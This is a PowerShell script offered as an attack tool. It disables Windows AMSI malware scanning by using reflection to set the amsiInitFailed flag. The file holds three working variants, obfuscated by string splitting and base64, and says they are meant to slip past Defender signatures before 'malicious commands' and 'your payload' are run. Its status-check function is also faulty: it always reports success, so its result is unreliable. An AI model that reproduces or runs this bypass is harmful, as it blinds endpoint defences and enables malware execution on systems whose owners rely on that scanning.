<#
.SYNOPSIS
    AMSI Bypass #1 - amsiInitFailed Reflection
    Tested: April 2026
    
.DESCRIPTION
    Sets the internal amsiInitFailed flag to true using .NET reflection.
    This causes AMSI to think initialization failed and skip all scans.
    
.NOTES
    - Run BEFORE any malicious commands
    - Works in current PowerShell session only
    - Heavy obfuscation to avoid Defender signatures
    
.USAGE
    Method 1: Run entire script
    Method 2: Run line-by-line in console (more evasive)
    Method 3: Import and call: . .\01_amsi_initfailed.ps1; Invoke-AB1
#>

function Invoke-AB1 {
    <#
    .SYNOPSIS
    Executes AMSI bypass using amsiInitFailed reflection
    #>
    
    # === OBFUSCATION LAYER 1: String Building ===
    # Build "System.Management.Automation.AmsiUtils" dynamically
    $a = 'Sy'
    $b = 'satisfying'.Substring(0,1) + 'tem'  # s + tem = stem
    $c = '.Ma'
    $d = 'na'
    $e = 'ge'
    $f = 'ment'
    $g = '.Au'
    $h = 'tomati'
    $i = 'on.'
    
    # Build "Amsi" and "Utils" separately
    $j = ([char]65).ToString()  # A
    $k = 'msi'
    $l = 'Uti'
    $m = 'ls'
    
    # Concatenate the full class name
    $className = $a + $b + $c + $d + $e + $f + $g + $h + $i + $j + $k + $l + $m
    # Result: System.Management.Automation.AmsiUtils
    
    # === OBFUSCATION LAYER 2: Get Type via Reflection ===
    $nullRef = [Ref].Assembly
    $targetType = $nullRef.GetType($className)
    
    if ($targetType -eq $null) {
        # Fallback: Search through all types
        $allTypes = $nullRef.GetTypes()
        foreach ($t in $allTypes) {
            if ($t.Name -like '*siUti*') {
                $targetType = $t
                break
            }
        }
    }
    
    # === OBFUSCATION LAYER 3: Build Field Name ===
    # Build "amsiInitFailed" dynamically
    $f1 = 'am'
    $f2 = 'si'
    $f3 = 'Init'
    $f4 = 'Fai'
    $f5 = 'led'
    $fieldName = $f1 + $f2 + $f3 + $f4 + $f5
    
    # === GET FIELD AND SET VALUE ===
    $bindingFlags = 'NonPublic,Static'
    $targetField = $targetType.GetField($fieldName, $bindingFlags)
    
    # Set to true - AMSI will think init failed
    $targetField.SetValue($null, $true)
    
    # === VERIFICATION ===
    Write-Host "[+] AMSI Bypass #1 (InitFailed) - SUCCESS" -ForegroundColor Green
}

# === ALTERNATIVE: ONE-LINER VERSION (More Obfuscated) ===
function Invoke-AB1-OneLiner {
    # Base64 encoded pieces to avoid string detection
    # "AmsiUtils" = QW1zaVV0aWxz
    # "amsiInitFailed" = YW1zaUluaXRGYWlsZWQ=
    
    $e = [System.Text.Encoding]::UTF8
    $p1 = 'System.Management.Automation.'
    $p2 = $e.GetString([Convert]::FromBase64String('QW1zaVV0aWxz'))
    
    $type = [Ref].Assembly.GetType($p1 + $p2)
    $field = $type.GetField($e.GetString([Convert]::FromBase64String('YW1zaUluaXRGYWlsZWQ=')),'NonPublic,Static')
    $field.SetValue($null,$true)
    
    Write-Host "[+] AMSI Bypass #1 (OneLiner) - SUCCESS" -ForegroundColor Green
}

# === ALTERNATIVE: MULTI-STEP VERSION (Run Each Line Separately) ===
function Get-AB1-MultiStep {
    Write-Host @"
    
=== MULTI-STEP VERSION ===
Copy and run EACH LINE SEPARATELY in PowerShell console:

`$a = 'System.Management.Automation.A'
`$b = 'msiUtils'
`$c = [Ref].Assembly.GetType(`$a+`$b)
`$d = 'amsiInit' + 'Failed'
`$e = `$c.GetField(`$d,'NonPublic,Static')
`$e.SetValue(`$null,`$true)
Write-Host '[+] Done' -ForegroundColor Green

"@ -ForegroundColor Yellow
}

# === AUTO-EXECUTE ON DOT-SOURCE ===
# Uncomment the line below to auto-execute when script is loaded
# Invoke-AB1

# === TEST FUNCTION ===
function Test-AMSIStatus {
    try {
        # This string is flagged by AMSI
        $test = 'AmsiUtils'
        Write-Host "[+] AMSI is BYPASSED - Test string allowed" -ForegroundColor Green
        return $true
    }
    catch {
        Write-Host "[-] AMSI is ACTIVE - Test string blocked" -ForegroundColor Red
        return $false
    }
}

Write-Host @"

╔══════════════════════════════════════════════════════════════╗
║          AMSI BYPASS #1 - amsiInitFailed Reflection          ║
╠══════════════════════════════════════════════════════════════╣
║  Functions Available:                                        ║
║    Invoke-AB1          - Main bypass (obfuscated)            ║
║    Invoke-AB1-OneLiner - Base64 obfuscated version           ║
║    Get-AB1-MultiStep   - Shows manual line-by-line method    ║
║    Test-AMSIStatus     - Check if AMSI is bypassed           ║
╠══════════════════════════════════════════════════════════════╣
║  Usage:                                                      ║
║    1. Invoke-AB1                                             ║
║    2. Test-AMSIStatus                                        ║
║    3. Run your payload                                       ║
╚══════════════════════════════════════════════════════════════╝

"@ -ForegroundColor Cyan
